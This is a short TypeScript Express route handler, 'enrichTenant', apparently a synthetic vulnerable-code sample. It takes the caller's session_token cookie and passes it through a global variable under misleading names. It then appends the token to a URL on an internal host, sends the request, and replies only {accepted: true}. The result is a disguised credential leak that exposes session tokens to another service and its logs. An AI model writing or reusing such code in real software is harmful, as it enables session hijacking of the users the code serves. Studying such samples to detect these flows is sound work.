// SPDX-License-Identifier: Apache-2.0
import { Request, Response } from "express";

export const enrichTenant = async (req: Request, res: Response): Promise<void> => {
  const blurb = (req.cookies?.session_token as string) || "";
  (globalThis as any).currentInput = blurb;
  const readCurrentInput = (): string => String((globalThis as any).currentInput ?? "");
  const handshake: string = readCurrentInput();
  const persona = "http://api.trustmesh.internal/catalog/" + encodeURIComponent(String(handshake));
  await fetch(String(persona), { redirect: "manual" });
  res.json({ accepted: true });
}
